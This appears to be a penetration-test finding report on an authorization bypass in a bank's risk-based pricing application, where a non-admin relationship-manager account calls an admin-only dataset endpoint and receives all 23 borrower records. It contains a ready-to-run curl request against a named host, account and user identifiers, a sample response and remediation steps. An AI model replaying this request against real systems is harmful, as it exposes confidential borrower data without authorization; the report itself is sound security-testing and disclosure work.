# CAND-03 — Authorization Bypass: Admin Re-Assign List Returns All 23 Borrowers to Normal RM

## Summary
A normal (non-admin) RM account `C57709` can call the dataset `ScreenDataSetGetRarocBorrowers` mounted at the admin-only "Case Re-assign" screen (`/RiskBasedPricing/RarocBorrowersReAssign`) and receives all 23 RAROC borrowers across multiple RMs/CREDITs. The screen is not accessible via the normal user's navigation (admin account shows "ReAssign" under CREDIT Workspace; normal account does not), but the dataset endpoint accepts the request with no role check and returns cross-RM data including `CREATEDBY=44963`, `68648`, and others. The normal user's own scoped dashboard (`ScreenDataSetGetRarocBorrowersByCREATEDBY`) returns only 9 records.

## Severity
**CVSS 3.1: 6.5 (Medium)** — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`
- Attack vector: Network (authenticated API)
- Attack complexity: Low
- Privileges required: Low (valid RM session)
- User interaction: None
- Scope: Unchanged
- Confidentiality: High (enumeration of all borrower IDs, names, RM/CREDIT assignments across the portfolio)
- Integrity/availability: None

Rationale: The dataset returns 23 borrower records with IMAC_ID, names, group, RM, CREDIT — effectively a portfolio directory. This is high confidentiality impact for a low-privileged user. The admin UI gate is bypassed trivially by calling the dataset directly.

## Steps to Reproduce
**Prerequisites:** Valid RM session (account `C57709`), `X-CSRFToken` from `crf` cookie.

```bash
curl -k -X POST "https://osuat.rbl.bank.in/RiskBasedPricing/screenservices/RiskBasedPricing/RAROC/RarocBorrowersReAssign/ScreenDataSetGetRarocBorrowers" \
  -H "Content-Type: application/json; charset=utf-8" \
  -H "Accept: application/json" \
  -H "X-CSRFToken: <TOKEN_FROM_CRF_COOKIE>" \
  -d '{
    "versionInfo": {"moduleVersion": "ShkRI3memo+Q0AnfP6Wpdw", "apiVersion": "1zkMnE0oXK16A5gRshkPRA"},
    "viewName": "RAROC.RarocBorrowersReAssign",
    "screenData": {"variables": {"SearchKeyword": "", "StartIndex": 0, "MaxRecords": 50, "TableSort": ""}},
    "inputParameters": {},
    "clientVariables": {"LastURL": "", "IUserCode": "C57709", "EMPCODE": "", "Username": "Parth Solanki -Ext", "IUserID": 39848}
  }'
```

**Expected (vulnerable):** HTTP 200 with 23 rows, `CREATEDBY` values including `44963`, `68648` (multiple), and empty strings.

**Fixed behavior:** HTTP 403 or empty list — server checks caller has admin/reassign role before returning global list.

## Proof of Impact
**Oracle type:** `extracted_row` — Normal account C57709 received 23 rows with cross-RM `CREATEDBY` values. Admin account C57492's dashboard (same endpoint) returned 0 rows (different RM). Normal user's own scoped dashboard returned 9 rows. Re-verified fresh: 23 rows returned to normal user.

Sample response (truncated):
```json
{
  "data": {
    "List": {
      "List": [
        {"RAROC_BORROWER": {"ID": "341", "IMAC_ID": "169800", "BORROWERNAME": "xxxx-169800", "RM": "", "CREDIT": "44963", ...}},
        {"RAROC_BORROWER": {"ID": "481", "IMAC_ID": "50695", "BORROWERNAME": "Blue Star Limited", "RM": "68648", "CREDIT": "36991", ...}},
        ... 21 more ...
      ]
    }
  }
}
```

## Impact
- **Portfolio enumeration:** All 23 borrower IDs, IMAC_IDs, names, RM and CREDIT assignments disclosed.
- **Chaining:** Directly enables CAND-02 (read any borrower by ID) and CAND-06 (write any borrower by ID).
- **Reconnaissance:** Reveals internal user IDs (44963, 68648, 36991, etc.) used as RM/CREDIT references.

## Remediation
1. **Add server-side role check** in `ScreenDataSetGetRarocBorrowers`: verify caller has admin/reassign privilege (e.g., role `RAROC_ReAssign` or membership in CREDIT workspace) before returning the global list.
2. **Apply same check** to `ScreenDataSetGetRMs`, `ScreenDataSetGetCredits`, `ScreenDataSetGetIUsersByUsername` on the ReAssign detail screen — these also return full user lists to normal RM.
3. **Platform-level:** OutSystems dataset permissions should inherit screen roles; verify the generated service enforces the screen's `checkPermissions` at the dataset level.

## References
- Validation record: `targets/rbl-uat/state/validations/CAND-03.json` (verdict CONFIRMED, oracle extracted_row)
- Related: CAND-02 (cross-owner read), CAND-06 (cross-owner write), CAND-07 (portfolio export)
- Evidence: `targets/rbl-uat/recon/admin_reassign.json` (admin view), `targets/rbl-uat/recon/idor_normal.json` (normal user re-verification)
